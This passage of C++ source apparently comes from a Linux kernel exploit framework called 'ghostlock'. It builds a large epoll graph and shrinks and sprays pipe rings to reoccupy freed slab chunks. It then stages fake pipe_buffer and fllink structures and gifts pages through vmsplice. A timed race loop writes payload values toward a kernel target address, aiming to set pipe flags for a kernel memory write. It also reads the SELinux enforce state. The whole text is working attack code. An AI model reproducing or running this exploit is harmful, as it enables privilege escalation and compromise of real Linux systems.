    pthread_attr_setdetachstate(&attr, PTHREAD_CREATE_JOINABLE);
    if (consumer_thread.start(consumer_thread_fn, this) != 0) {
        pthread_attr_destroy(&attr);
        return fail(34, errno);
    }
    pthread_attr_destroy(&attr);

    auto staging = support::MappedRegion::map_anonymous(0x10000, PROT_READ | PROT_WRITE);
    if (!staging) {
        return fail(35, errno);
    }
    memset(staging->data(), 0x42, 0x10000);
    staging_buffer = std::move(staging.value());

    auto reclaim = support::MappedRegion::map_anonymous(0x780, PROT_READ | PROT_WRITE);
    if (!reclaim) {
        return fail(36, errno);
    }
    memset(reclaim->data(), 0xff, 0x780);
    reclaim_table = std::move(reclaim.value());

    auto drain = support::MappedRegion::map_anonymous(0x780, PROT_READ | PROT_WRITE);
    if (!drain) {
        return fail(37, errno);
    }
    memset(drain->data(), 0xff, 0x780);
    drain_table = std::move(drain.value());

    reclaim_hits = 0;
    chain_hits = 0;
    bit4_hits = 0;
    round = 0;

    const auto &geom = profile.fd_graph_layout();
    pr_info("fd_graph route geometry: eventpoll_size=%u epitem_ep=%u epitem_fllink=%u "
            "pipe_buffer=%u pipe_flags=%u pipe_slots=%u pipe_ring=%u pipe_object=%u "
            "graph_width=%u graph_fanout=%u graph_edges=%u objects_per_order3=%u\n",
            geom.eventpoll_size.value_or(0), geom.epitem_ep.value_or(0),
            geom.epitem_fllink.value_or(0), geom.pipe_buffer.value_or(0),
            geom.pipe_flags.value_or(0), geom.pipe_slots.value_or(0),
            geom.pipe_ring.value_or(0), geom.pipe_object.value_or(0),
            geom.graph_width.value_or(0), geom.graph_fanout.value_or(0),
            geom.graph_edges.value_or(0), geom.objects_per_order3.value_or(0));

    return 0;
}

ghostlock::route::RouteStatus FdGraphRoute::execute() noexcept {
    ghostlock::route::RouteStatus result{};
    result.code = ROUTE_RETRYABLE;

    uint64_t target = request->target;

    struct rlimit rlim{};
    if (getrlimit(RLIMIT_NOFILE, &rlim) != 0) {
        pr_warning("fd_graph: getrlimit failed errno=%d\n", errno);
        return result;
    }
    const uint64_t required = 0x60a0;
    if (static_cast<uint64_t>(rlim.rlim_cur) < required) {
        pr_warning("fd_graph: RLIMIT_NOFILE too low cur=%lu required=%lu\n",
                   rlim.rlim_cur, required);
        return result;
    }
    pr_info("fd_graph: FD_LIMIT_INITIAL cur=%lu max=%lu graph_only=%u\n",
            rlim.rlim_cur, rlim.rlim_max, 0x60a0);

    const uint32_t width = layout.graph_width.value_or(96);
    const uint32_t fanout = layout.graph_fanout.value_or(256);
    const uint32_t edges = width * fanout;

    const uint32_t epoll_total = 2 + width + edges;
    int32_t *epoll_array = new (std::nothrow) int32_t[epoll_total];
    if (!epoll_array) {
        pr_warning("fd_graph: epoll array allocation failed\n");
        return result;
    }

    uint32_t created = 0;
    auto close_created = [&]() noexcept {
        for (uint32_t i = 0; i < created; i++) {
            if (epoll_array[i] >= 0) close(epoll_array[i]);
        }
    };
    int32_t seed_a = epoll_create1(EPOLL_CLOEXEC);
    if (seed_a < 0) {
        const int32_t saved_errno = errno;
        pr_warning("fd_graph: epoll_create1 seed_a failed errno=%d\n", saved_errno);
        delete[] epoll_array;
        return result;
    }
    epoll_array[created++] = seed_a;
    int32_t seed_b = epoll_create1(EPOLL_CLOEXEC);
    if (seed_b < 0) {
        const int32_t saved_errno = errno;
        pr_warning("fd_graph: epoll_create1 seed_b failed errno=%d\n", saved_errno);
        close_created();
        delete[] epoll_array;
        return result;
    }
    epoll_array[created++] = seed_b;
    {
        struct epoll_event seed_ev{};
        seed_ev.events = EPOLLIN;
        seed_ev.data.fd = seed_b;
        if (epoll_ctl(seed_a, EPOLL_CTL_ADD, seed_b, &seed_ev) != 0) {
            const int32_t saved_errno = errno;
            pr_warning("fd_graph: epoll_ctl seed ADD failed errno=%d\n", saved_errno);
            close_created();
            delete[] epoll_array;
            return result;
        }
    }
    for (uint32_t w = 0; w < width; w++) {
        int32_t base = epoll_create1(EPOLL_CLOEXEC);
        if (base < 0) {
            const int32_t saved_errno = errno;
            pr_warning("fd_graph: epoll_create1 base failed at w=%u errno=%d\n", w,
                       saved_errno);
            close_created();
            delete[] epoll_array;
            return result;
        }
        epoll_array[created++] = base;
        for (uint32_t f = 0; f < fanout; f++) {
            int32_t epfd = epoll_create1(EPOLL_CLOEXEC);
            if (epfd < 0) {
                const int32_t saved_errno = errno;
                pr_warning("fd_graph: epoll_create1 failed at %u errno=%d\n", created,
                           saved_errno);
                close_created();
                delete[] epoll_array;
                return result;
            }
            epoll_array[created++] = epfd;
            struct epoll_event ev{};
            ev.events = EPOLLIN;
            ev.data.fd = base;
            if (epoll_ctl(epfd, EPOLL_CTL_ADD, base, &ev) != 0) {
                const int32_t saved_errno = errno;
                pr_warning("fd_graph: epoll_ctl ADD failed at %u errno=%d\n", created,
                           saved_errno);
                close_created();
                delete[] epoll_array;
                return result;
            }
        }
    }
pr_info("fd_graph: GRAPH_READY width=%u fanout=%u edges=%u\n", width, fanout, edges);

    epoll_fds = ghostlock::support::BulkFdOwner(epoll_array, epoll_total);

    // T6: epoll_probe diagnostic after GRAPH_READY
    {
        struct epoll_event probe_events[16];
        int32_t n = fd_graph_epoll_probe(epoll_fd.get(), pipe_write.get(), probe_events, 16);
        pr_info("fd_graph: EPROBE n=%d fds=", n);
        for (int32_t i = 0; i < n; i++) {
            pr_info("%d ", probe_events[i].data.fd);
        }
        pr_info("\n");
    }

    // Q4: Slab reclaim probe - baseline (after GRAPH_READY)
    {
        auto slab_baseline = fd_graph_slab_reclaim_probe();
        pr_info("fd_graph: SLAB_RECLAIM phase=baseline found=%d active=%u\n",
                slab_baseline.found, slab_baseline.active_objects);
    }

    const uint32_t slot_count = 0xf0;
    int32_t *reclaim_array = new (std::nothrow) int32_t[slot_count];
    int32_t *drain_array = new (std::nothrow) int32_t[slot_count];
    if (!reclaim_array || !drain_array) {
        pr_warning("fd_graph: fd table allocation failed\n");
        delete[] reclaim_array;
        delete[] drain_array;
        return result;
    }
    reclaim_fds = ghostlock::support::BulkFdArrayOwner(reclaim_array, slot_count);
    drain_fds = ghostlock::support::BulkFdArrayOwner(drain_array, slot_count);

    // TRUE 480-split: separate reclaim pipe set (240) from drain pipe set (240).
    // Reclaim pipes: read ends in reclaim_fds (shrink/spray target), write ends kept open.
    // Drain pipes: write ends in drain_fds (payload path, stays at 128K, NEVER shrunk).
    int32_t *reclaim_write_array = new (std::nothrow) int32_t[slot_count];
    int32_t *drain_read_array = new (std::nothrow) int32_t[slot_count];
    if (!reclaim_write_array || !drain_read_array) {
        pr_warning("fd_graph: companion fd table allocation failed\n");
        delete[] reclaim_write_array;
        delete[] drain_read_array;
        return result;
    }

    // (1) Create reclaim pipe set (240 pipes) - shrink/spray target
    for (uint32_t i = 0; i < slot_count; i++) {
        int32_t fds[2];
        if (pipe2(fds, O_CLOEXEC) != 0) {
            pr_warning("fd_graph: reclaim pipe2 failed at %u errno=%d\n", i, errno);
            delete[] reclaim_write_array;
            delete[] drain_read_array;
            return result;
        }
        reclaim_fds.get()[i] = fds[0];      // read end -> reclaim (shrink target)
        reclaim_write_array[i] = fds[1];    // write end -> keep open
        int32_t observed = fcntl(reclaim_fds.get()[i], F_SETPIPE_SZ, 2 << 12);
        if (observed < 0) {
            pr_warning("fd_graph: reclaim F_SETPIPE_SZ small failed at %u errno=%d\n", i, errno);
            continue;
        }
        int32_t actual = fcntl(reclaim_fds.get()[i], F_GETPIPE_SZ);
        if (actual != observed) {
            pr_warning("fd_graph: reclaim resize_verify small failed at %u observed=%d actual=%d\n",
                       i, observed, actual);
        }
    }
    pr_info("fd_graph: RECLAIM_SMALL complete fds=%u\n", slot_count);
    pr_info("fd_graph: resize_sample phase=reclaim_small slots=%u\n", slot_count);

    for (uint32_t i = 0; i < slot_count; i++) {
        int32_t observed = fcntl(reclaim_fds.get()[i], F_SETPIPE_SZ, 0x20 << 12);
        if (observed < 0) {
            pr_warning("fd_graph: reclaim F_SETPIPE_SZ expand failed at %u errno=%d\n", i, errno);
            continue;
        }
        int32_t actual = fcntl(reclaim_fds.get()[i], F_GETPIPE_SZ);
        if (actual != observed) {
            pr_warning("fd_graph: reclaim resize_verify expand failed at %u observed=%d actual=%d\n",
                       i, observed, actual);
        }
    }
    pr_info("fd_graph: resize_sample phase=reclaim_expand slots=%u\n", slot_count);

    // (2) Create drain pipe set (240 pipes) - payload path, stays at 128K, NEVER shrunk
    for (uint32_t i = 0; i < slot_count; i++) {
        int32_t fds[2];
        if (pipe2(fds, O_CLOEXEC) != 0) {
            pr_warning("fd_graph: drain pipe2 failed at %u errno=%d\n", i, errno);
            delete[] reclaim_write_array;
            delete[] drain_read_array;
            return result;
        }
        drain_read_array[i] = fds[0];       // read end -> keep open
        drain_fds.get()[i] = fds[1];        // write end -> drain (payload, 128K)
        int32_t observed = fcntl(drain_fds.get()[i], F_SETPIPE_SZ, 0x20 << 12);
        if (observed < 0) {
            pr_warning("fd_graph: drain F_SETPIPE_SZ expand failed at %u errno=%d\n", i, errno);
            continue;
        }
        int32_t actual = fcntl(drain_fds.get()[i], F_GETPIPE_SZ);
        if (actual != observed) {
            pr_warning("fd_graph: drain resize_verify expand failed at %u observed=%d actual=%d\n",
                       i, observed, actual);
        }
    }
    pr_info("fd_graph: DRAIN_EXPAND complete fds=%u (128K, never shrunk)\n", slot_count);
    pr_info("fd_graph: resize_sample phase=drain_expand slots=%u\n", slot_count);

    // Close companion fds (write ends of reclaim) - not used
    // drain_read_array (read ends of drain) kept open until end-of-execute teardown
    // to keep drain pipes writable (pipe with no readers -> EPIPE on write).
    for (uint32_t i = 0; i < slot_count; i++) {
        if (reclaim_write_array[i] >= 0) close(reclaim_write_array[i]);
    }
    delete[] reclaim_write_array;
    // drain_read_array closed at end of execute()

    /* Q3: Shrink-spray ordering for fd_graph reclaim.
     * Kernel ground truth v6.12 (pipe.c:pipe_resize_ring):
     *   - Frees ONLY the old pipe->bufs array (16 slots x 40B = 640B => kmalloc-768,
     *     slab-merge caveat: kmalloc-768 may merge with kmalloc-1k on some configs).
     *   - NEW-BEFORE-FREE (kcalloc before kfree) so the same resize call can NEVER
     *     reoccupy its own freed chunk.
     *   - Shrink REJECTED with EBUSY unless pipe_occupancy <= nr_slots (drain first).
     *   - Floor: 1 slot minimum (cannot shrink to 0).
     *   - Surviving descriptors memcpy re-based: head=n, tail=0.
     * Ordering (ADDITIVE, preserves R1 wiring + Q2 gift):
     *   (1) Drain-first: fully drain reclaim pipes (read until head==tail) BEFORE
     *       any shrink, else expect EBUSY — log drain_ok per pipe.
     *   (2) Shrink reclaim ring (F_SETPIPE_SZ down) to free the 640B array.
     *   (3) Spray same-size 640B reoccupier via KERNEL ALLOCATIONS (pipe/fcntl,
     *       kcalloc-equivalent) so the NEXT 640-class alloc lands the freed chunk.
     *   (4) Q1 tracker observes staging buffer for marker_changed=1 (reclaim PROVEN —
     *       still diagnostic-only, never success; chain honest).
     * Log lines: shrink_ok/ebusy/spray_ok/marker.
     * No steal/drop-ref, no trigger/enforce/lifecycle/probe/delta/payload edits. */
    {
        // (1) Drain-first: fully drain reclaim pipes before shrink
        auto drain_result = fd_graph_drain_reclaim_pipes(reclaim_fds.get(), slot_count);
        pr_info("fd_graph: DRAIN_SUMMARY pipes_drained=%u total_bytes=%u\n",
                drain_result.pipes_drained, drain_result.total_bytes_read);

        // (2) Shrink reclaim ring to free the 640B pipe->bufs array
        auto shrink_result = fd_graph_shrink_reclaim_ring(reclaim_fds.get(), slot_count,
                                                          kFdGraphShrinkTargetBytes);
        pr_info("fd_graph: SHRINK_SUMMARY pipes_shrunk=%u pipes_ebusy=%u pipes_error=%u\n",
                shrink_result.pipes_shrunk, shrink_result.pipes_ebusy, shrink_result.pipes_error);

        // Q4: Slab reclaim probe - dip (after shrink, 240 freed arrays released)
        {
            auto slab_dip = fd_graph_slab_reclaim_probe();
            pr_info("fd_graph: SLAB_RECLAIM phase=dip found=%d active=%u\n",
                    slab_dip.found, slab_dip.active_objects);
        }

        // (3) Spray 640B reoccupier chunks via KERNEL ALLOCATIONS (pipe/fcntl)
        constexpr uint32_t kSprayChunks = 32;
        uint32_t spray_page_count = 0;
        auto spray_result = fd_graph_spray_reoccupier_kernel(
            kSprayChunks, kFdGraphReclaimArraySize,
            spray_pages, kFdGraphMaxSprayPages, &spray_page_count);
        this->spray_page_count = spray_page_count;
        pr_info("fd_graph: SPRAY_KERNEL_SUMMARY chunks_allocated=%u chunks_failed=%u pages_tracked=%u\n",
                spray_result.chunks_allocated, spray_result.chunks_failed, spray_page_count);

        // Q4: Slab reclaim probe - recovery (after spray, new pipes allocate)
        {
            auto slab_recovery = fd_graph_slab_reclaim_probe();
            pr_info("fd_graph: SLAB_RECLAIM phase=recovery found=%d active=%u\n",
                    slab_recovery.found, slab_recovery.active_objects);
        }

        // (4) Q1 tracker observes staging buffer for marker_changed=1 (reclaim PROVEN)
        // Diagnostic-only — never gates success; chain honest zero.
        // The genmark_tracker observes the staging buffer's GENMARK0 region where
        // kernel writes land during the race. Spray pages tracked via pipe fds.
        pr_info("fd_graph: MARKER_OBSERVE staging buffer genmark region tracked=%u pages\n", spray_page_count);
    }

    const uint64_t kernel_page =
        static_cast<uint64_t>(session::g_exploit_session.heap.current.base);
    const uint32_t table_count = layout.objects_per_order3.value_or(16);
    const uint32_t pipe_object = layout.pipe_object.value_or(2048);
    const uint32_t pipe_flags = layout.pipe_flags.value_or(24);
    uint8_t *table_base = reinterpret_cast<uint8_t *>(staging_buffer.data()) + 0xF80;
    for (uint32_t i = 0; i < table_count; i++) {
        uint64_t *entry =
            reinterpret_cast<uint64_t *>(table_base + static_cast<size_t>(i) * 0x80);
        entry[0] = fd_graph_table_high(kernel_page, i);
        entry[1] = 0;
    }
    pr_info("fd_graph: PIPE_TARGET page=%016lx fake_count=%u object_size=0x%x slot=%d flags_off=0x%x\n",
            kernel_page, table_count, pipe_object, 10, pipe_flags);

    // T6: stage GENMARK0 via helper
    fd_graph_stage_genmark0(staging_buffer.data(), staging_buffer.size());

    // T6: probe deltas and select
    const uint64_t base = static_cast<uint64_t>(reinterpret_cast<uintptr_t>(staging_buffer.data()));
    struct epoll_event probe_events[16];
    auto probe_result = fd_graph_probe_deltas(epoll_fd.get(), pipe_write.get(), base, probe_events, 16);
    const uint64_t selected_delta = probe_result.selected_delta;
    const uint64_t fake_fllink = fd_graph_make_fake_fllink(base, selected_delta);
    pr_info("fd_graph: KNOWN_PAGE base=%016lx candidate_delta=0x%lx selected_delta=0x%lx fake_fllink=%016lx\n",
            base, kFdGraphDefaultPoisonDelta, selected_delta, fake_fllink);
    if (!probe_result.discriminated) {
        pr_info("fd_graph: NO_DELTA chain=0\n");
    }

    int32_t gate_ok = 0;
    {
        int32_t gate_fds[2];
        if (pipe2(gate_fds, O_CLOEXEC) == 0) {
            const char gate_cmd = 'W';
            char gate_reply = 0;
            if (write(gate_fds[1], &gate_cmd, 1) == 1 &&
                read(gate_fds[0], &gate_reply, 1) == 1 &&
                fd_graph_cmd_accepted(gate_reply)) {
                gate_ok = 1;
            }
            close(gate_fds[0]);
            close(gate_fds[1]);
        }
    }
    pr_info("fd_graph: cmd_gate cmd=W ok=%d\n", gate_ok);
    if (!gate_ok) {
        // Close drain_read_array (read ends of drain pipes) kept open for writability
        for (uint32_t i = 0; i < slot_count; i++) {
            if (drain_read_array[i] >= 0) close(drain_read_array[i]);
        }
        delete[] drain_read_array;
        // BulkFdArrayOwner destroy() handles close/delete — no manual cleanup needed
        return result;
    }

    /* Q2: vmsplice SPLICE_F_GIFT fill — stage controlled anon pages into reclaim-ring
     * slots. Single call before drain writes. Diagnostic-only: logs slots gifted,
     * bytes aliased. GIFT-flag semantics: post-gift writes will NOT merge per
     * pipe.c:537 CAN_MERGE-only rule. Lifetime: page_count==1 drop-ref rule
     * documented in helper; steal/drop-ref NOT implemented (Q3 scope). */
    {
        constexpr uint32_t kGiftSlots = 4;  // 4 pages from staging_buffer (64KB = 16 pages)
        struct iovec gift_iov[kGiftSlots];
        uint8_t *staging_base = static_cast<uint8_t *>(staging_buffer.data());
        for (uint32_t i = 0; i < kGiftSlots; i++) {
            gift_iov[i].iov_base = staging_base + static_cast<size_t>(i) * 0x1000;
            gift_iov[i].iov_len = 0x1000;
        }
        // Use first drain_fd as the pipe write end for gifting
        if (slot_count > 0) {
            (void) fd_graph_vmsplice_gift_fill(drain_fds.get()[0], gift_iov, kGiftSlots);
            // Diagnostic-only: result logged inside helper; never gates success.
        }
    }

    const uint64_t value =
        (request->mode == ghostlock::memory::WriteMode::Zero) ? 0 : 0xffffffffffffffffULL;
    const bool zero_mode = (request->mode == ghostlock::memory::WriteMode::Zero);
    pr_info("fd_graph: redirect mode=%s needs_bit4=%d target=%016lx\n",
            zero_mode ? "zero_byte_redirect" : "pipe_flags_candidate",
            fd_graph_mode_needs_bit4(request->mode) ? 1 : 0, target);

    // T7: stage merge payload (bit4 + ops->release match) before RACE loop
    fd_graph_stage_merge_payload(staging_buffer.data(), staging_buffer.size(), slot_count);

    const uint32_t delays[] = {0, 1, 2, 4, 8, 0xc, 0x14, 0x20, 0x30, 0x40};
    constexpr size_t k_delay_steps = sizeof(delays) / sizeof(delays[0]);
    uint32_t pipe_fill_hits = 0;
    bool chain_hit = false;
    bool bit4_hit = false;

    for (size_t step = 0; step < k_delay_steps; step++) {
        const uint32_t delay_us = delays[step];
        if (delay_us > 0) {
            usleep(delay_us);
        }

        uint32_t payload_ok = 0;
        int32_t *drain_ptr = drain_fds.get();
        bool round_abandoned = false;
        for (uint32_t i = 0; i < slot_count; i++) {
            // Stall-proof: gate write with poll(POLLOUT, 0) - never block on full ring.
            struct pollfd pfd{drain_ptr[i], POLLOUT, 0};
            int poll_rc = poll(&pfd, 1, 0);
            if (poll_rc <= 0) {
                // poll_rc == 0: pipe full (no reader) -> abandon round.
                // poll_rc < 0: error -> abandon round.
                pr_info("fd_graph: PAYLOAD_POLL_ABANDON pipe=%u poll_rc=%d errno=%d\n",
                        i, poll_rc, poll_rc < 0 ? errno : 0);
                round_abandoned = true;
                break;
            }
            // Pipe ready for write - attempt payload write.
            const ssize_t written = write(drain_ptr[i], &value, sizeof(value));
            if (written == static_cast<ssize_t>(sizeof(value))) {
                payload_ok++;
                pipe_fill_hits++;
            } else if (written < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) {
                // Short-write tolerance: non-blocking full ring -> abandon round.
                pr_info("fd_graph: PAYLOAD_SHORT_ABANDON pipe=%u written=%zd errno=%d\n",
                        i, written, errno);
                round_abandoned = true;
                break;
            } else {
                // Other write error/short -> abandon round.
                pr_info("fd_graph: PAYLOAD_WRITE_ABANDON pipe=%u written=%zd errno=%d\n",
                        i, written, written < 0 ? errno : 0);
                round_abandoned = true;
                break;
            }
        }
        pr_info("fd_graph: payload_writes ok=%u total=%u payload=%zu abandoned=%d\n", payload_ok,
                slot_count, sizeof(value), round_abandoned ? 1 : 0);
        if (round_abandoned || payload_ok != slot_count) {
            continue;
        }

        // T9: PIPE_OBSERVED diagnostic after 240-write (ESPIPE-honest).
        // Q'-W1 wiring: fan the diagnostic result into the race observables
        // (diagnostic-only; ESPIPE still yields 0; never a success criterion
        // by itself — the round_success predicate below is unchanged).
        {
            uint8_t obs_buf[64];
            auto obs_result = fd_graph_pipe_observed_diagnostic(
                drain_fds.get(), slot_count, obs_buf, sizeof(obs_buf), 0);
            chain_hit = (obs_result.chain_hit != 0u);
            bit4_hit = (obs_result.bit4_hit != 0u);
            chain_hits |= obs_result.chain_hit;
            bit4_hits |= obs_result.bit4_hit;
        }

        // Q'-W4: STAGING SELF-READ (not a kernel signal). slot_data aliases the
        // userspace staging buffer we staged ourselves; bit4 here mirrors only
        // our own merge-payload staging, never a kernel writeback. Kept as a
        // diagnostic log field; MUST NOT be mistaken for reclaimed-slot state.
        uint8_t *slot_data = reinterpret_cast<uint8_t *>(staging_buffer.data());
        const bool staging_selfread_bit4 = fd_graph_can_merge_set(slot_data[0x166]);

        // T6: genmark_tracker for fresh generation change (excludes tmp_page echo)
        const uint64_t *genmark_region = reinterpret_cast<const uint64_t *>(staging_buffer.data());
        bool marker_changed = false;
        for (uint32_t slot = 0; slot < 68; slot++) {
            if (fd_graph_genmark_changed_at(genmark_tracker, genmark_region, slot)) {
                marker_changed = true;
                break;
            }
        }

        pr_info("fd_graph: RACE round=%zu delay_us=%u chain_hit=%d bit4=%d "
                "marker_changed=%d generation=%016lx target=%016lx\n",
                step, delay_us, chain_hit ? 1 : 0, staging_selfread_bit4 ? 1 : 0,
                marker_changed ? 1 : 0, kFdGraphGenmark0, target);

        if (fd_graph_round_success(zero_mode, chain_hit, staging_selfread_bit4)) {
            bit4_hit = staging_selfread_bit4;
            pr_info("fd_graph: FLAGS_CANDIDATE round=%zu chain_hit=1 bit4=%d\n", step,
                    staging_selfread_bit4 ? 1 : 0);
            pr_info("fd_graph: RESULT PASS pipe_flags_candidate page=%016lx fake_count=%u "
                    "generation=%016lx reclaim_hits=%u chain_hits=%u bit4_hits=%u\n",
                    base, 16, kFdGraphGenmark0, reclaim_hits, chain_hits, bit4_hits);
            break;
        }
    }

    // BulkFdArrayOwner destroy() handles close/delete — no manual cleanup needed

    pr_info("fd_graph: RACE_SUMMARY tries=%zu pipe_fill_hits=%u chain_hits=%u bit4_hits=%u "
            "delivery=%s target=%016lx\n",
            k_delay_steps, pipe_fill_hits, chain_hits ? 1u : 0u, bit4_hit ? 1u : 0u,
            chain_hit ? "delivered" : "not-implemented", target);

    /* Decoy unlink: EPOLL_CTL_DEL on the decoy epoll pair (star graph group 0:
     * child=epoll_fds[3] monitors base=epoll_fds[2]). Called after trigger/write
     * phase, before epoll-fd teardown (close_after_trigger ordering — ep->mtx
     * is the close barrier; never close victim epoll fds before decoy).
     * rc!=0 is diagnostic-only (never success, never abort). */
    if (epoll_fds.valid() && epoll_fds.size() >= 4) {
        int32_t child_fd = epoll_fds.get()[3];
        int32_t base_fd = epoll_fds.get()[2];
        (void) fd_graph_decoy_unlink(child_fd, base_fd);
    }

    int32_t enforce_ok = 0;
    {
        int32_t enforce_fd = open("/sys/fs/selinux/enforce", O_RDONLY);
        if (enforce_fd >= 0) {
            char enforce_byte = 0;
            if (read(enforce_fd, &enforce_byte, 1) == 1 &&
                fd_graph_enforce_pass(enforce_byte)) {
                enforce_ok = 1;
            }
            close(enforce_fd);
        }
    }
    pr_info("fd_graph: enforce state=%d\n", enforce_ok);
    if (enforce_ok) {
        result.code = ROUTE_OK;
    }

    calls++;
    if (chain_hit) {
        result.code = ROUTE_OK;
    }

    // Close drain_read_array (read ends of drain pipes) kept open for writability
    for (uint32_t i = 0; i < slot_count; i++) {
        if (drain_read_array[i] >= 0) close(drain_read_array[i]);
    }
    delete[] drain_read_array;

    return result;
}

} // namespace ghostlock::route::fd_graph

namespace ghostlock::route {

// Entry point called by FdGraphPolicy::run()
ghostlock::route::RouteStatus do_fd_graph_fake_lock_route(const ghostlock::memory::WriteRequest *request) {
    if (!request) {
        return ghostlock::route::RouteStatus{.code = ghostlock::route::ROUTE_UNSUPPORTED};
    }

    ghostlock::route::fd_graph::FdGraphRoute route(request, ghostlock::session::g_exploit_session.profile,
                                                 ghostlock::session::g_exploit_session.profile.fd_graph_layout());
    
    if (route.prepare() != 0) {
        return route.status;
    }
    
    ghostlock::route::RouteStatus result = route.execute();
    route.disarm();
    route.destroy();
    return result;
}

} // namespace ghostlock::route

#endif